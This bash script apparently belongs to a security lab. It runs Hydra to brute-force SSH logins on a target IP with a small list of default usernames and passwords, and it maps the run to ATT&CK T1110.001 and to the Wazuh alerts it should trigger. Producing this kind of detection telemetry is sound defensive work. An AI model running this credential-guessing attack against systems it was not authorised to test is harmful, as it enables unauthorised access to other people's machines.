#!/usr/bin/env bash
# =============================================================================
# ATT&CK Technique : T1110.001 – Brute Force: Password Guessing
# Description      : Runs Hydra against the SSH service on the lab target to
#                    simulate a credential-stuffing / password-spray attack.
# Expected log src : /var/log/auth.log (target) → Wazuh rule 5503 / 5710
# SAFETY           : Only targets the lab IP passed in as $1. No hardcoded
#                    host. Do NOT run against systems you do not own.
# =============================================================================

set -euo pipefail

TARGET="$1"

if [[ -z "$TARGET" ]]; then
  echo "Usage: $0 <TARGET_IP>"
  echo "  Example: $0 192.168.56.101"
  exit 1
fi

# Small, intentionally weak wordlist — enough to generate auth-failure telemetry
# without a real crack attempt.
USERLIST=$(mktemp)
PASSLIST=$(mktemp)

cat > "$USERLIST" <<EOF
root
admin
user
ubuntu
splunk
EOF

cat > "$PASSLIST" <<EOF
password
123456
admin
toor
letmein
EOF

echo "[*] Target        : $TARGET"
echo "[*] Technique     : T1110.001 – SSH Brute Force"
echo "[*] Tool          : hydra"
echo "[*] Userlist      : $USERLIST ($(wc -l < "$USERLIST") entries)"
echo "[*] Passlist      : $PASSLIST ($(wc -l < "$PASSLIST") entries)"
echo "[*] Starting brute-force — watch /var/log/auth.log on the target..."
echo ""

hydra \
  -L "$USERLIST" \
  -P "$PASSLIST" \
  -t 4 \
  -vV \
  -o /tmp/hydra-ssh-results.txt \
  ssh://"$TARGET"

echo ""
echo "[*] Done. Results saved to /tmp/hydra-ssh-results.txt"
echo "[*] Expected Wazuh alert: 'SSH brute force' (rule 5503 / 5710)"

# Cleanup temp files
rm -f "$USERLIST" "$PASSLIST"
